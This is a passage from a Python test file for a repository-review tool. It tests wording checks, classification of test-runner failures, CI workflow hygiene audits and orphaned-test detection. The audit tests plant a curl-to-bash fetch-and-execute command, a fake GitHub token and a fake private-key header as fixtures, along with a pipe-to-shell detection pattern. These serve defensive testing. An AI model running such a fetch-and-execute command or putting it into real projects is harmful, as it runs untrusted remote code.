            "<p>At-a-glance results.</p>"
            "<h2>Revenue at a glance</h2>"
            "<p>See key metrics at a glance.</p>"
            "<p>Easy-to-scan charts.</p>"
        )
        self.assertEqual(len(meta["flagged"]), 6, meta["flagged"])
        clean = words_check.check(
            "<p>FY2027 revenue growth by valuation tier.</p>"
            "<p>The barcode is easy to scan.</p>"
            "<p>Spotted the error at a glance.</p>"
            "<p>At a glance, I knew the tire was flat.</p>"
            "<p>She could see the damage at a glance.</p>"
            "<p>Check each patient's status at a glance.</p>"
            "<p>The law requires a plain-English contract.</p>"
            "<p>Request a lease in plain English.</p>"
        )
        self.assertEqual(clean["flagged"], [])

    def test_old_check_distinguishes_import_and_collection_failures_from_assertions(self):
        # Missing symbol import on old code -> depends-on-change (always flagged; --strict exits 1)
        d = repo(
            {"mod.py": "def existing():\n    return 1\n"},
            {"mod.py": "def existing():\n    return 1\ndef added():\n    return 2\n",
             "tests/test_mod.py": "import unittest\nfrom mod import added\n"
                                  "class T(unittest.TestCase):\n"
                                  "    def test_added(self): self.assertEqual(added(), 2)\n"},
        )
        cmd = [sys.executable, "-m", "unittest", "discover", "-s", "tests"]
        r = old_check.run("main", cmd, DEFAULTS, d)
        self.assertEqual(r["outcome"], "depends-on-change", r)
        self.assertTrue(old_check.flagged(r))
        self.assertIn("ImportError", r["tests_said"])
        self.assertIn("? depends-on-change", old_check.render(r))
        cli = lambda *a: subprocess.run([sys.executable, "-P", "-m", "overbuilt", "old", *a, "--", *cmd], cwd=d,
                                        capture_output=True, text=True, env=dict(os.environ, PYTHONPATH=str(ROOT)))
        self.assertEqual((cli().returncode, cli("--strict").returncode), (0, 1))
        self.assertIn("? depends-on-change", cli().stdout)
        # Separate stdout/stderr pipes on old-code run match change-side run (fd1 != fd2 -> unnoticed, flagged)
        r_fd = old_check.run("main", [sys.executable, "-c",
                             "import os,sys; sys.exit(int(os.path.samestat(os.fstat(1),os.fstat(2))))"], DEFAULTS, d)
        self.assertEqual((r_fd["outcome"], old_check.flagged(r_fd)), ("unnoticed", True), r_fd)
        # Assertion failure on old code -> noticed with first failing line
        d2 = repo(
            {"mod.py": "def calc(x):\n    return x\n"},
            {"mod.py": "def calc(x):\n    return x + 1\n",
             "tests/test_mod.py": "import unittest, mod\n"
                                  "class T(unittest.TestCase):\n"
                                  "    def test_calc(self): self.assertEqual(mod.calc(1), 2)\n"},
        )
        r2 = old_check.run("main", [sys.executable, "-m", "unittest", "tests/test_mod.py"], DEFAULTS, d2)
        self.assertEqual(r2["outcome"], "noticed", r2)
        self.assertIn("FAIL:", r2["tests_said"])
        # Real throwaway runner transcripts (pytest 9.0.2, cargo, go 1.22+) must all promote
        real_pytest = (
            "==================================== ERRORS ====================================\n"
            "_________________________ ERROR collecting test_mod.py _________________________\n"
            "ImportError while importing test module '/tmp/pyt/test_mod.py'.\n"
            "Hint: make sure your test modules/packages have valid Python names.\n"
            "Traceback:\n"
            "/usr/lib/python3.12/importlib/__init__.py:90: in import_module\n"
            "    return _bootstrap._gcd_import(name[level:], package, level)\n"
            "           ^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^\n"
            "test_mod.py:1: in <module>\n"
            "    from mod import added\n"
            "E   ImportError: cannot import name 'added' from 'mod' (/tmp/pyt/mod.py)\n"
            "=========================== short test summary info ============================\n"
            "ERROR test_mod.py\n"
            "!!!!!!!!!!!!!!!!!!!! Interrupted: 1 error during collection !!!!!!!!!!!!!!!!!!!!\n"
            "1 error in 0.05s\n"
        )
        real_cargo = (
            "   Compiling demo v0.1.0 (/tmp/cargo-tx)\n"
            "error[E0432]: unresolved import `demo::added`\n"
            " --> tests/api.rs:1:5\n"
            "  |\n"
            "1 | use demo::added;\n"
            "  |     ^^^^^^-----\n"
            "  |           |\n"
            "  |           no `added` in the root\n\n"
            "For more information about this error, try `rustc --explain E0432`.\n"
            "error: could not compile `demo` (test \"api\") due to 1 previous error\n"
        )
        real_go = (
            "# example.com/demo [example.com/demo.test]\n"
            "./demo_test.go:3:35: undefined: Added\n"
            "FAIL\texample.com/demo [build failed]\n"
            "FAIL\n"
        )
        # Runner marker classification (crash veto + closed-template full-line allowlist, linear time)
        for state, code, raw, want in (
            ("unclear", 2, real_pytest, "depends-on-change"),
            ("unclear", 101, real_cargo, "depends-on-change"),
            ("fail", 1, real_go, "depends-on-change"),
            ("unclear", 2, real_go, "depends-on-change"),
            ("unclear", 2, "E   ModuleNotFoundError: No module named 'new_mod'\nInterrupted: 1 error during collection\n1 error in 0.3s\n", "depends-on-change"),
            ("unclear", 2, "E   ImportError: cannot import name 'foo' from 'mod'\nInterrupted: 1 error during collection\n1 failed in 0.3s\n", "unclear"),
            ("unclear", 2, "E   ImportError: cannot import name 'foo' from 'mod'\nInterrupted: 1 error during collection\nIllegal instruction\n", "unclear"),
            ("unclear", 2, "E   ImportError: cannot allocate memory\nInterrupted: 1 error during collection\n", "unclear"),
            ("unclear", 2, "test_x.py:1: in <module>\n    worker timed out after 30s\nE   ImportError: cannot import name 'foo' from 'mod'\nInterrupted: 1 error during collection\n", "unclear"),
            ("unclear", 2, "test_x.py:1: in <module>\n    Error: OOMKilled\nE   ImportError: cannot import name 'foo' from 'mod'\nInterrupted: 1 error during collection\n", "unclear"),
            ("unclear", 2, real_pytest + "ERROR OOMKilled\n", "unclear"),
            ("fail", 1, real_go + "# OOMKilled\n", "unclear"),
            ("unclear", 101, real_cargo.replace("use demo::added;", "worker exited with status 137 (OOMKilled)"), "unclear"),
            ("unclear", 101, "error[E0432]: unresolved import `cannot allocate memory`\nerror: could not compile `demo`\n", "unclear"),
            ("fail", 1, "FAIL a.test.js\nCannot find module './new'\n1 | Error: EMFILE: too many open files\n", "unclear"),
            ("unclear", 2, "____ ERROR collecting test_x.py ____\n==== 1 error in 0.3s ====\n", "unclear"),
            ("fail", 2, "____ ERROR collecting test_x.py ____\nE   ImportError: cannot import name 'foo' from 'mod'\n==== 1 error in 0.3s ====\n", "unclear"),
            ("unclear", 2, "____ ERROR collecting x.py ____\nInterrupted: user requested cancellation during collection\n", "unclear"),
            ("unclear", 2, "Interrupted: 1 error during collection was interrupted by user\n", "unclear"),
            ("unclear", 2, "____ ERROR collecting x.py ____\nE   ImportError: cannot import name 'foo' from 'mod'\nE   OSError: No space left on device\n!!!!!!!! Interrupted: 2 errors during collection !!!!!!!!\n", "unclear"),
            ("unclear", 2, "WARNING: ERROR collecting metrics\nKeyboardInterrupt\n", "unclear"),
            ("unclear", 2, "____ ERROR collecting test_x.py ____\n!!!! KeyboardInterrupt !!!!\n==== 1 error in 0.45s ====\n", "unclear"),
            ("unclear", 101, "error: could not compile `app` (lib test)\nCaused by:\n  process didn't exit successfully: rustc (signal: 9, SIGKILL: kill)\n", "unclear"),
            ("unclear", 101, "error[E0425]: cannot find function `new_fn` in this scope\nerror: could not compile `app`\nworker crashed (exit code 139)\n", "unclear"),
            ("unclear", 101, "error[E0425]: cannot find function `new_fn` in this scope\nnote: rustc exited with status 137 (OOMKilled)\nerror: could not compile `app`\n", "unclear"),
            ("unclear", 101, "error[E0425]: cannot find function `new_fn` in this scope\nwarning: build worker timed out after 60s\nerror: could not compile `app`\n", "unclear"),
            ("unclear", 101, "error: failed to write to target/debug/deps/lib.rmeta: No space left on device (os error 28)\nerror: could not compile `app` (lib test) due to 1 previous error\n", "unclear"),
            ("unclear", 2, "SIGILL: illegal instruction\nFAIL\tpkg/b [build failed]\n", "unclear"),
            ("unclear", 2, "panic: test timed out after 10s\nFAIL\tpkg/a 10.1s\nFAIL\tpkg/b [build failed]\n", "unclear"),
            ("unclear", 2, "./app.go:8:2: internal compiler error: unexpected node\nFAIL\tapp [build failed]\n", "unclear"),
            ("unclear", 2, "./app.go:8:2: could not import fmt (open /tmp/fmt.a: too many open files)\nFAIL\tapp [build failed]\n", "unclear"),
            ("unclear", 2, "./app.go:8:12: pattern data/*: open data: permission denied\nFAIL\tapp [build failed]\n", "unclear"),
            ("unclear", 2, "E   ImportError: libfoo.so: failed to map segment from shared object\nInterrupted: 1 error during collection\n", "unclear"),
            ("fail", 1, "FAIL a.test.ts\nerror TS5033: Could not write file 'out.js': EACCES: permission denied\n", "unclear"),
            ("fail", 1, "FAIL a.test.js\nworker timed out: Cannot find module './new'\n", "unclear"),
            ("unclear", 2, "FAIL\tpkg/api [build failed]\n", "unclear"),
            ("fail", 1, "Segmentation fault (core dumped)\n", "unclear"),
            ("fail", 1, "fatal error: runtime: out of memory\n", "unclear"),
            ("fail", 1, "+++ Timeout +++\n", "unclear"),
            ("fail", 1, "Failed: Timeout >1.0s\n", "unclear"),
            ("fail", 1, "Aborted (core dumped)\n", "unclear"),
            ("fail", 1, "Terminated by SIGTERM\n", "unclear"),
            ("fail", 1, "--- FAIL: TestFoo (0.00s)\nsignal: killed\nFAIL\tpkg\t0.03s\n", "unclear"),
            ("fail", 1, "FAIL src/a.test.ts\nTest Suites: 1 failed, 1 total\nTests: 0 total\nCannot find package './new'\n", "depends-on-change"),
            ("fail", 1, "FAIL a.test.js\n● Test suite failed to run\nCannot find module './new'\n", "depends-on-change"),
            ("fail", 1, "FAIL src/a.test.ts\n● Test suite failed to run\nsrc/a.test.ts:1:10 - error TS2305: Module '\"./mod\"' has no exported member 'added'.\n", "depends-on-change"),
            ("fail", 1, "FAIL a.test.js\n● lazy load\nCannot find module './foo'\n    at Object.<anonymous> (a.test.js:5:1)\n", "noticed"),
            ("unclear", 101, "error[E0425]: cannot find function `new_fn` in this scope\nFor more information about this error, try `rustc --explain E0425`.\nerror: could not compile `app` (lib test) due to 1 previous error\n", "depends-on-change"),
            ("unclear", 3, "ImportError: cannot import name 'foo' from 'mod'\n", "unclear"),
            ("fail", 3, "ImportError: cannot import name 'foo' from 'mod'\n", "noticed"),
            ("fail", 1, "Failed to load runner configuration\n", "noticed"),
            ("fail", 1, "ERROR: test_bad (unittest.loader._FailedTest.test_bad)\nFailed to import test module: test_bad\nERROR: runTest (sample.T.runTest)\nValueError: boom\nFAILED (errors=2)\n", "noticed"),
            ("fail", 1, 'FAILED tests/test_timeout.py::test_timeout - AssertionError: assert "aborted" == "ok"\n=== 1 failed in 0.02s ===\n', "noticed"),
            ("fail", 1, "--- FAIL: TestStatus (0.00s)\n    status_test.go:8: got aborted, want ok\n", "noticed"),
            ("fail", 1, '● returns Timeout\nExpected: "Timeout"\nReceived: "ok"\n', "noticed"),
            ("fail", 101, "thread 't' panicked at src/lib.rs:5:9:\nleft: Timeout\ntest t ... FAILED\ntest result: FAILED. 0 passed; 1 failed\n", "noticed"),
        ):
            got, _ = old_check._classify_old_failure(state, code, raw, "fallback")
            self.assertEqual(got, want, raw)
        import time
        adversarial = "\n".join([
            "Tests:" + " " * 50000 + "x",
            "=" * 50000 + "x",
            "_" * 50000 + "ERROR collecting",
            "!" * 50000 + "Interrupted: 1 error during collection",
            "\n" * 100000 + "AssertionError: boom",
        ])
        t0 = time.monotonic()
        got_big, _ = old_check._classify_old_failure("fail", 1, adversarial, "fallback")
        self.assertEqual(got_big, "noticed")
        self.assertLess(time.monotonic() - t0, 0.5, "classification must stay linear on 50k-char adversarial lines")

    def test_audit_check_flags_hygiene_defects_without_echoing_secrets_and_honours_allow_paths(self):
        import contextlib, io, time
        from overbuilt import cli
        fake_gh = "ghp_" + "A1b2C3d4E5f6" * 3
        fake_pem = "-" * 5 + "BEGIN RSA " + "PRIVATE KEY" + "-" * 5
        pinned_sha = "3d3c42e5aac5ba805825da76410c181273ba90b1"
        dirty = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/ci.yml": (
                    f"steps:\n  - uses: actions/checkout@v4 # tag\n"
                    f"  - uses: org/repo/.github/workflows/reuse.yml@{fake_gh}\n"
                    f"  - uses: actions/checkout@{pinned_sha}\n"
                    "  - uses: ./local-action\n"
                    "  - run: curl -fsSL https://example.invalid/install.sh | bash\n"
                ),
                ".github/actions/setup/action.yml": "runs:\n  steps:\n    - uses: actions/setup-python@v5\n",
                ".env": "DEBUG=1\n",
                ".env.example": "DEBUG=0\n",
                "keys/id_ed25519.pub": "ssh-ed25519 AAAA\n",
                "docs/install.md": "curl -fsSL https://example.invalid/install.sh | sh\n",
                "app.py": f"KEY = '{fake_gh}'\nPEM = '{fake_pem}'\n",
                "tests/fixtures/secret.pem": f"{fake_pem}\n",
            },
        )
        cfg = {**DEFAULTS, "audit_allow_paths": ["tests/fixtures/*"]}
        r = audit_check.run("main", cfg, dirty)
        kinds = sorted(f["kind"] for f in r["findings"])
        self.assertEqual(
            kinds,
            ["pipe_to_shell", "secret_material", "secret_material", "secret_material", "sensitive_file",
             "unpinned_action", "unpinned_action", "unpinned_action"],
            r,
        )
        self.assertEqual(r["files_checked"], 7)
        self.assertEqual(r["files_skipped"], 1)
        blob = audit_check.render(r) + json.dumps(r)
        for hidden in (fake_gh, "secret.pem", ".env.example", "id_ed25519.pub", "docs/install.md", pinned_sha):
            self.assertNotIn(hidden, blob)

        old_cwd = os.getcwd()
        try:
            os.chdir(dirty)
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(cli.main(["audit", "--base", "main"]), 0)
                self.assertEqual(cli.main(["audit", "--base", "main", "--strict", "--json"]), 1)
                self.assertEqual(cli.main(["audit", "--base", "no-such-ref"]), 2)
        finally:
            os.chdir(old_cwd)

        for bad in ('["*"]', '["C:/fixtures/*"]', '[".git/*"]', '["../outside/*"]'):
            bad_cfg = repo({".overbuilt.toml": f"audit_allow_paths = {bad}\n"}, {"a.py": "x = 1\n"})
            with self.assertRaises(Fail):
                load_config(bad_cfg)

        t0 = time.monotonic()
        self.assertIsNone(audit_check._PIPE_SHELL_RE.search("curl " + "a" * 50000))
        self.assertLess(time.monotonic() - t0, 0.2)

    def test_audit_check_flags_ci_workflow_hygiene_and_pages_concurrency(self):
        sha = "3d3c42e5aac5ba805825da76410c181273ba90b1"
        bad = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/bad-pr.yml": (
                    "name: pr\n"
                    "on:\n  pull_request:\n"
                    "permissions: write-all\n"
                    "jobs:\n"
                    "  build:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    steps:\n"
                    f"      - uses: actions/checkout@{sha}\n"
                    "      - name: nested step timeout does not count as job timeout\n"
                    "        timeout-minutes: 5\n"
                    "        run: echo ok\n"
                ),
                ".github/workflows/bad-pages.yml": (
                    "name: pages\n"
                    "on:\n  push:\n    branches: [main]\n"
                    "permissions:\n  contents: read\n  pages: write\n"
                    "concurrency:\n  group: pages\n  cancel-in-progress: true\n"
                    "jobs:\n"
                    "  deploy:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 15\n"
                    "    steps:\n"
                    f"      - uses: actions/deploy-pages@{sha}\n"
                ),
                ".github/workflows/clean-pr.yml": (
                    "name: clean\n"
                    "on:\n  pull_request:\n"
                    "permissions:\n  contents: read\n"
                    "concurrency:\n  group: clean-${{ github.ref }}\n  cancel-in-progress: true\n"
                    "jobs:\n"
                    "  test:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 15\n"
                    "    steps:\n"
                    f"      - uses: actions/checkout@{sha}\n"
                    "  reused:\n"
                    f"    uses: org/repo/.github/workflows/reused.yml@{sha}\n"
                ),
                ".github/workflows/clean-pages.yml": (
                    "name: clean-pages\n"
                    "on:\n  push:\n    branches: [main]\n"
                    "permissions:\n  contents: read\n  pages: write\n"
                    "concurrency:\n  group: pages\n  cancel-in-progress: false\n"
                    "jobs:\n"
                    "  deploy:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 15\n"
                    "    steps:\n"
                    f"      - uses: actions/deploy-pages@{sha}\n"
                ),
                ".github/workflows/clean-cron.yml": (
                    "name: cron\n"
                    "on:\n  schedule:\n    - cron: '0 6 * * *'\n"
                    "permissions:\n  contents: read\n"
                    "jobs:\n"
                    "  run:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 10\n"
                    "    steps:\n"
                    f"      - uses: actions/checkout@{sha}\n"
                ),
            },
        )
        r = audit_check.run("main", DEFAULTS, bad)
        by_file = {}
        for f in r["findings"]:
            by_file.setdefault(f["file"], []).append(f["kind"])
        self.assertEqual(
            sorted(by_file[".github/workflows/bad-pr.yml"]),
            ["workflow_broad_permissions", "workflow_missing_concurrency", "workflow_missing_timeout"],
            r,
        )
        self.assertEqual(
            by_file[".github/workflows/bad-pages.yml"],
            ["workflow_pages_cancel_in_progress"],
            r,
        )
        for clean in (
            ".github/workflows/clean-pr.yml",
            ".github/workflows/clean-pages.yml",
            ".github/workflows/clean-cron.yml",
        ):
            self.assertNotIn(clean, by_file, r)

        # Regressions: quoted keys, flow concurrency, token-shaped job id redaction,
        # subdirectory cwd, symlink skip, heredoc permissions, dispatch input named push,
        # and echo mentioning actions/deploy-pages.
        fake_tok = "ghp_" + "A1b2C3d4E5f6" * 3
        edge = repo(
            {"sub/keep.txt": "ok\n"},
            {
                ".github/workflows/quoted-and-flow.yml": (
                    "on: push\n"
                    '"jobs":\n'
                    f'  "{fake_tok}":\n'
                    "    runs-on: ubuntu-latest\n"
                    "    concurrency: { group: pages, cancel-in-progress: true }\n"
                    "    steps:\n"
                    f"      - uses: actions/deploy-pages@{sha}\n"
                ),
                ".github/workflows/heredoc-and-dispatch.yml": (
                    "on:\n"
                    "  workflow_dispatch:\n"
                    "    inputs:\n"
                    "      push:\n"
                    "        type: boolean\n"
                    "permissions:\n  contents: read\n"
                    "jobs:\n"
                    "  check:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 10\n"
                    "    concurrency: { group: check, cancel-in-progress: true }\n"
                    "    steps:\n"
                    f"      - uses: actions/checkout@{sha}\n"
                    "      - run: |\n"
                    "          echo actions/deploy-pages@v4\n"
                    "          permissions: write-all\n"
                ),
            },
        )
        # Run from subdirectory to prove HEAD/repo_root resolution works regardless of cwd.
        re_ = audit_check.run("main", DEFAULTS, edge / "sub")
        eby = {}
        for f in re_["findings"]:
            eby.setdefault(f["file"], []).append(f["kind"])
        self.assertEqual(
            sorted(eby[".github/workflows/quoted-and-flow.yml"]),
            ["secret_material", "workflow_missing_concurrency", "workflow_missing_timeout", "workflow_pages_cancel_in_progress"],
            re_,
        )
        self.assertNotIn(".github/workflows/heredoc-and-dispatch.yml", eby, re_)
        self.assertNotIn(fake_tok, audit_check.render(re_) + json.dumps(re_))

        # Symlink workflow at HEAD is ignored (not followed).
        sym_repo = repo({"README.md": "hi\n"}, {"target.yml": "on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n"})
        target_wf = sym_repo / "target.yml"
        sym_wf = sym_repo / ".github" / "workflows" / "sym.yml"
        sym_wf.parent.mkdir(parents=True, exist_ok=True)
        sym_wf.symlink_to(target_wf)
        subprocess.run(["git", "-C", str(sym_repo), "add", ".github/workflows/sym.yml"], check=True)
        subprocess.run(
            ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "-C", str(sym_repo), "commit", "-m", "sym"],
            check=True,
            stdout=subprocess.DEVNULL,
        )
        self.assertEqual(audit_check.run("main", DEFAULTS, sym_repo)["findings"], [])

        # Indentless sequence under on:, quoted "uses": for Pages action, and nested inline dispatch mapping.
        final_edge = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/indentless-on.yml": (
                    "on:\n"
                    "- push\n"
                    "jobs:\n"
                    "  deploy:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 10\n"
                    "    concurrency: { group: pages, cancel-in-progress: true }\n"
                    "    steps:\n"
                    f'      - "uses": actions/deploy-pages@{sha}\n'
                ),
                ".github/workflows/inline-dispatch.yml": (
                    "on: {workflow_dispatch: {inputs: {push: {type: boolean}}}}\n"
                    "jobs:\n"
                    "  check:\n"
                    "    runs-on: ubuntu-latest\n"
                    "    timeout-minutes: 10\n"
                    "    steps:\n"
                    f"      - uses: actions/checkout@{sha}\n"
                ),
            },
        )
        fe = audit_check.run("main", DEFAULTS, final_edge)
        fby = {}
        for f in fe["findings"]:
            fby.setdefault(f["file"], []).append(f["kind"])
        self.assertEqual(
            sorted(fby[".github/workflows/indentless-on.yml"]),
            ["workflow_missing_concurrency", "workflow_pages_cancel_in_progress"],
            fe,
        )
        self.assertNotIn(".github/workflows/inline-dispatch.yml", fby, fe)

    def test_orphans_check_finds_unselected_and_gated_tests_and_reports_undetermined(self):
        import contextlib, io
        from overbuilt import cli
        d = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/ci.yml": (
                    "jobs:\n  test:\n    steps:\n"
                    "      - run: |\n"
                    "          pytest tests/unit --ignore=tests/unit/test_skip.py\n"
                    "          cargo test\n"
                    "          go test ./...\n"
                    "          turbo build\n"
                ),
                "Cargo.toml": (
                    "[package]\nname = \"demo\"\nversion = \"0.1.0\"\n"
                    "[[test]]\nname = \"live\"\npath = \"tests/live_test.rs\"\nrequired-features = [\"live\"]\n"
                ),
                "tests/unit/test_ok.py": "def test_ok(): assert True\n",
                "tests/unit/test_skip.py": "def test_skip(): assert True\n",
                "tests/slow/test_orphan.py": "def test_orphan(): assert True\n",
                "tests/basic_test.rs": "fn test_basic() {}\n",
                "tests/live_test.rs": "#![cfg(feature = \"live\")]\nfn test_live() {}\n",
                "pkg/a_test.go": "package pkg\nfunc TestA() {}\n",
                "pkg/int_test.go": "//go:build integration\n\npackage pkg\nfunc TestInt() {}\n",
                "scripts/local-gate.sh": "cargo test --features live\ngo test -tags integration ./...\n",
            },
        )
        r = orphans_check.run(DEFAULTS, d)
        orphan_files = [o["file"] for o in r["orphans"]]
        self.assertEqual(orphan_files, ["pkg/int_test.go", "tests/live_test.rs", "tests/slow/test_orphan.py", "tests/unit/test_skip.py"])
        self.assertEqual(r["selected"], ["pkg/a_test.go", "tests/basic_test.rs", "tests/unit/test_ok.py"])
        self.assertEqual(r["undetermined"], [])
        self.assertEqual(r["flags"], [])
        rendered = orphans_check.render(r)
        self.assertIn("requires Rust feature(s) live", rendered)
        self.assertIn("requires Go build tag(s) integration", rendered)

        r_local = orphans_check.run(DEFAULTS, d, gate_script="scripts/local-gate.sh")
        self.assertEqual([o["file"] for o in r_local["orphans"]], ["tests/slow/test_orphan.py", "tests/unit/test_skip.py"])

        cfg_all = {**DEFAULTS, "gate_commands": ["pytest", "cargo test --all-features", "go test -tags integration ./..."]}
        self.assertEqual(orphans_check.run(cfg_all, d)["orphans"], [])

        with self.assertRaises(Fail):
            orphans_check.run(DEFAULTS, d, gate_script="../escape.sh")

        # Edge cases: malformed package.json/Cargo.toml shapes, folded YAML, cd scoping, npm arg forwarding,
        # pytest node IDs, Cargo default features / root -p scoping, Go OR build tags, explicit empty gate_commands.
        d2 = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/ci.yml": (
                    "jobs:\n  t:\n    steps:\n"
                    "      - run: >-\n"
                    "          pytest\n"
                    "          tests/a/test_one.py::test_x\n"
                    "        shell: bash\n"
                    "      - run: python -B -m pip install .\n"
                    "      - run: |\n"
                    "          cd sub\n"
                    "          pytest tests/*.py --ignore-glob=tests/test_ig*\n"
                    "      - run: npm test -- web/a.test.js\n"
                    "      - run: cargo test\n"
                    "      - run: go test -race ./...\n"
                ),
                "package.json": json.dumps({"scripts": {"test": "vitest run"}}),
                "Cargo.toml": (
                    "[package]\nname = \"root\"\nversion = \"0.1.0\"\n"
                    "[workspace]\nmembers = [\"child\"]\n"
                    "[features]\ndefault = [\"on\"]\non = [\"inner\"]\ninner = []\n"
                ),
                "child/Cargo.toml": "[package]\nname = \"child\"\nversion = \"0.1.0\"\ntest = true\n",
                "tests/a/test_one.py": "def test_x(): pass\n",
                "tests/b/test_two.py": "def test_y(): pass\n",
                "sub/tests/test_sub.py": "def test_s(): pass\n",
                "sub/tests/test_ig.py": "def test_ig(): pass\n",
                "sub/tests/nested/test_deep.py": "def test_d(): pass\n",
                "web/a.test.js": "test('a', () => {})\n",
                "web/b.test.js": "test('b', () => {})\n",
                "tests/default_feat_test.rs": "#![cfg(feature = \"inner\")]\nfn test_d() {}\n",
                "child/tests/child_test.rs": "fn test_c() {}\n",
                "pkg/or_test.go": "//go:build integration || e2e\n\npackage pkg\nfunc TestOr() {}\n",
                "pkg/norace_test.go": "//go:build !race\n\npackage pkg\nfunc TestNoRace() {}\n",
            },
        )
        r2 = orphans_check.run(DEFAULTS, d2)
        self.assertEqual(r2["selected"], ["sub/tests/test_sub.py", "tests/a/test_one.py", "tests/default_feat_test.rs", "web/a.test.js"])
        self.assertEqual([o["file"] for o in r2["orphans"]],
                         ["child/tests/child_test.rs", "pkg/norace_test.go", "sub/tests/nested/test_deep.py",
                          "sub/tests/test_ig.py", "tests/b/test_two.py", "web/b.test.js"])
        self.assertTrue(any("pkg/or_test.go" in u for u in r2["undetermined"]), r2["undetermined"])
        self.assertEqual(
            sorted(orphans_check.run({**DEFAULTS, "gate_commands": ["cargo test -p root -p child"]}, d2)["selected"]),
            ["child/tests/child_test.rs", "tests/default_feat_test.rs"],
        )
        self.assertIn("remainder undetermined", orphans_check.render({**r2, "orphans": []}))
        for weird in ("tests/test_array[].py", "tests/[z-a]*.py", "tests/[]]*.py"):
            self.assertFalse(orphans_check._matches_path_arg("tests/test_ok.py", weird))

        # Monorepo opaque orchestrators (pnpm + turbo / --filter) stay undetermined instead of 100% false orphans,
        # and non-test helper/config files inside tests/ are excluded from orphan candidates (#44).
        d3 = repo(
            {"README.md": "hi\n"},
            {
                ".github/workflows/ci.yml": (
                    "jobs:\n  t:\n    steps:\n"
                    "      - run: pnpm test\n"
                    "      - run: pnpm --filter=web test:e2e\n"
                    "      - run: pytest tests/testLogin.py\n"
                ),
                "package.json": json.dumps({"scripts": {"test": "turbo test"}}),
                "apps/web/src/app.test.ts": "test('ok', () => {})\n",
                "src/__tests__/login.ts": "test('login', () => {})\n",
                "tests/testLogin.py": "def test_login(): pass\n",
                "tests/test_missed.py": "def test_m(): pass\n",
                "tests/e2e/package.json": "{}\n",
                "tests/e2e/package-lock.json": "{}\n",
                "tests/e2e/playwright.config.js": "export default {}\n",
                "tests/e2e/serve.mjs": "console.log('hi')\n",
                "tests/e2e/README.md": "# notes\n",
                "tests/e2e/.gdignore": "\n",
            },
        )
        r3 = orphans_check.run(DEFAULTS, d3)
        self.assertEqual(r3["checked"], 4)
        self.assertEqual(r3["selected"], ["tests/testLogin.py"])
        self.assertEqual([o["file"] for o in r3["orphans"]], ["tests/test_missed.py"])
        self.assertTrue(any("turbo test" in u for u in r3["undetermined"]), r3["undetermined"])
        self.assertTrue(any("pnpm --filter=web test:e2e" in u for u in r3["undetermined"]), r3["undetermined"])
        r_bun = orphans_check.run({**DEFAULTS, "gate_commands": ["bun apps/web/src/app.test.ts"]}, d3)
        self.assertEqual(r_bun["selected"], ["apps/web/src/app.test.ts"])
        r_direct = orphans_check.run({**DEFAULTS, "gate_commands": ["node tests/e2e/serve.mjs"]}, d3)
        self.assertIn("tests/e2e/serve.mjs", r_direct["selected"])
        self.assertNotIn("tests/e2e/package.json", r_direct["selected"])
        zero_out = orphans_check.render({
            "sources": [".github/workflows/ci.yml"], "commands": ["pnpm test"], "checked": 0,
            "selected": [], "orphans": [], "undetermined": ["opaque gate"], "flags": [],
        })
        self.assertIn("nothing was checked", zero_out)
        self.assertNotIn("all tracked test files matched", zero_out)
        caveat_out = orphans_check.render({
            "sources": [".github/workflows/ci.yml"], "commands": ["pytest -k fast"], "checked": 1,
            "selected": ["tests/test_a.py"], "orphans": [], "undetermined": ["pytest filter '-k fast'"], "flags": [],
        })
        self.assertNotIn("all tracked test files matched", caveat_out)
        self.assertIn("see undetermined notes", caveat_out)
        (d2 / "package.json").write_text("[]\n")
        (d2 / ".overbuilt.toml").write_text("gate_commands = []\n")
        r_empty = orphans_check.run(load_config(d2), d2)
        self.assertEqual((r_empty["commands"], r_empty["selected"]), ([], []))

        old_cwd = os.getcwd()
        try:
            os.chdir(d)
            with contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
                self.assertEqual(cli.main(["tests", "--orphans", "--strict"]), 0)
                self.assertEqual(cli.main(["tests", "--gate-script", "scripts/local-gate.sh"]), 2)
        finally:
            os.chdir(old_cwd)


    def test_process_check_measures_waiting_times_and_summarizes_medians_without_flagging(self):
        pr1 = {
            "number": 10, "title": "t1", "additions": 20, "deletions": 0,
            "files": [{"path": "app.py", "additions": 20, "deletions": 0}],
            "createdAt": "2026-01-01T10:00:00Z", "mergedAt": "2026-01-01T11:45:00Z",
            "comments": [
                {"body": "please fix", "createdAt": "2026-01-01T10:30:00Z"},
                {"body": "post-merge note", "createdAt": "2026-01-02T10:00:00Z"},
            ],
            "reviews": [{"body": "lgtm", "submittedAt": "2026-01-01T11:20:00Z"}],
            "commits": [
                {"committedDate": "2026-01-01T09:50:00Z"},
                {"committedDate": "2026-01-01T10:35:00Z"},
                {"committedDate": "2026-01-01T10:40:00Z"},
                {"committedDate": "2026-01-01T11:25:00Z"},
            ],
        }
        r1 = process_check.measure(pr1)
        self.assertEqual(r1["first_response_minutes"], 30.0)
        self.assertEqual(r1["fix_to_look_minutes"], [40.0, 20.0])
        self.assertEqual(r1["fix_to_look_median_minutes"], 30.0)
        self.assertEqual(r1["fix_to_look_worst_minutes"], [40.0, 20.0])
        self.assertEqual(r1["ready_to_merge_minutes"], 105.0)
        self.assertEqual(r1["waiting_share"], 0.857)
        self.assertFalse(any("wait" in f for f in r1["flags"]), "wait metrics must stay informational")
        self.assertIn("wait (info): first note 30m; fix-to-look median 30m (worst: 40m, 20m); ready-to-merge 105m (86% waiting)",
                      process_check.render(r1))

        unmerged = {**pr1, "number": 11, "mergedAt": None, "reviews": [],
